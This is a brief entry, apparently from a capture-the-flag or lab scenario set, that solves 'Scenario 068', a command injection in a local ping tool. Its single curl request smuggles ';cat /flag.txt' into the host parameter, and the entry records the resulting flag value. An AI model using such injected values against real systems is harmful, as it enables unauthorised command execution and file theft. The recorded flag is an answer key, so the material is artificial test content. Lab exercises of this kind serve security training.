# Scenario 068 — Command injection (ping)

```
curl 'http://localhost:8068/tools/ping?host=127.0.0.1;cat+/flag.txt'
```
Output contains `FLAG{53912b4cc2c4cfa9732c4a4a65806fc0}`.
